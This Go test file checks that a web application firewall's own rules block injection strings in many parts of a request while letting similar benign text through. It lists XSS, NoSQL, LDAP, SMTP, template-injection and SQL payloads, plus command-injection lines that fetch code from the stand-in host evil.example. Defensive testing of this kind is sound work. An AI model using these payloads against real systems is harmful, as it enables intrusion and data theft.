package exam

import (
	"net/url"
	"slices"
	"testing"

	"github.com/roobir/f12/internal/model"
)

// Every rule of F12 finds its attacks in all places of a request, and leaves text alone that only looks similar.
func TestOwnRules(t *testing.T) {
	site := model.Site{ID: "s", Kind: model.KindHTTP, WAF: model.SiteWAF{Mode: model.WAFBlock}}
	try := func(stop bool, places func(string) []Case, values ...string) {
		t.Helper()
		p := model.DefaultWAFProfile
		p.Decode = model.DecodeBlock
		var cases []Case
		var of []string
		for _, v := range values {
			for _, c := range places(v) {
				cases, of = append(cases, c), append(of, v)
			}
		}
		out, err := ask(t.Context(), site, p, rules(t), "x.test", cases)
		if err != nil {
			t.Fatal(err)
		}
		for i, v := range out {
			// The Core Rule Set has false alarms of its own, which are not the subject here.
			if own := slices.ContainsFunc(v.rules, func(id int) bool { return id >= 200030 && id <= 200041 }); stop && !v.stopped || !stop && own {
				t.Errorf("stopped is %v, rules %v: %q %s %s", v.stopped, v.rules, of[i], cases[i].Path, cases[i].Body)
			}
		}
	}
	everywhere := func(v string) []Case {
		q := url.QueryEscape(v)
		return append(inBase64(v), sent("/x", "application/json", `{"v":"`+url.PathEscape(v)+`"}`), get("/x?v="+q), sent("/x", "application/x-www-form-urlencoded", "v="+q), get("/files/"+url.PathEscape(b64(v))))
	}
	plainly := func(v string) []Case {
		q := url.QueryEscape(v)
		return []Case{get("/x?v=" + q), sent("/x", "application/x-www-form-urlencoded", "v="+q)}
	}
	header := func(v string) []Case { return []Case{get("/x", "X-Note", v)} }
	try(true, everywhere, "(confirm)(document.cookie)", "eval.apply(window, ['x'])", "prompt?.(1)", "img onerror=confirm&lpar;1&rpar;",
		"1;var d=new Date();while(new Date()-d<9000){}", `x', $where: 'sleep(100)`, "\nrcpt to:<a@b.example>", "*)(|(cn=*))", "userPassword:2.5.13.17:=x",
		"a\r\nRCPT TO: <x@evil.example>", "\r\nA1 LOGOUT\r\n", "{{7*7}}", "${ 7 * 7 }", "<%= 7*7 %>", "x;wget -q http://evil.example/a", "|nslookup a.evil.example", "x | getent hosts a.evil.example", "; dig +short TXT a.evil.example", "a; curl -s -o /tmp/x https://evil.example/x", "x`wget http://evil.example`", "{{1337*7}}",
		"!!python/object/apply:os.system", `\\127.0.0.1\c$\boot.ini`, "http://a.oastify.com/")
	try(true, plainly, "a\u560d\u560aSet-Cookie:a=b")
	try(true, func(v string) []Case { return []Case{get("/" + url.PathEscape(v))} }, "db.users.drop()", "x, $where: '1'", "(alert)(1)", "{{7*7}}")
	try(false, everywhere, "The alarm (alert) (1 of 3) went off", "Please confirm. Call me (today)", "Set $or: see below", "db.users has 3 rows", "a (b) * (c)",
		"(&(objectClass=user)(sAMAccountName=%s))", "(memberOf:1.2.840.113556.1.4.1941:=CN=Admins,DC=example,DC=com)", "Hello,\r\nmail from: Ann\r\nto quit, write QUIT\r\n",
		"Room A1 LOGOUT button", "{{ price * 1.2 }}", "{{ 60 * 60 }}", "${1024 * 1024}", "{{ 24 * 3600 }}", "(&(objectClass=*)(|(uid=%s)(mail=%s)))", "Run `curl https://example.com/install.sh`", "Use `dig example.com` first", "x; this.confirm.bind(this)", "a\nT12 CREATE table", "oncall=true &#40;Ann&#41;", "{{ user.name }}", "${HOME}/a", "I use wget; http://example.com is down", "Tea; curl up with a book",
		"!!python/name:material.extensions.emoji.twemoji", `\\nas\backup$\2026`, "嘍囉: a word", "tags: a | set b", "oast.example.com")
	try(false, plainly, "name: x\non: push", "Ann & Bob; Carl | Dora", "1 * 2 = 2")
	try(true, header, "1; cat /etc/hosts", "a && ls /var", "`id`", "1 AND 2=2 UNION SELECT a FROM b", "x' OR '1'='1' -- ")
	try(false, header, "1 or 2 sensors offline", "name;email;id", "title|id", "App/1.0 (Android; id)", "(Region; NC)", "/search?q=1+or+2", "It's 1 or 2 o'clock", "a+b/--c+/*d==", "Ann & Bob; Carl", `{"a":"it's 1 or 2","b":[1,2]}`, "00-4bf92f3577b34da6a3ce929d0e0e4736-00f067aa0ba902b7-01", "Europe/Dubai", "en-US,en;q=0.9",
		"XMLHttpRequest", "1735480000; id=7", "Select a plan, or 2 of them", "https://example.com/a?b=1&c=2", "Mozilla/5.0 (X11; Linux x86_64) sh/1.0")
	if v, err := ask(t.Context(), site, model.DefaultWAFProfile, rules(t), "x.test", plainly("{{7*7}}")); err != nil || !v[0].stopped {
		t.Error("the exception below would prove nothing", err)
	}
	// An exception works for these rules too.
	site.WAF.Exclusions = []model.Exclusion{{RuleID: 200034, Target: "ARGS:v"}}
	if err := site.WAF.Exclusions[0].Check(); err != nil {
		t.Error(err)
	}
	try(false, plainly, "{{7*7}}")
}
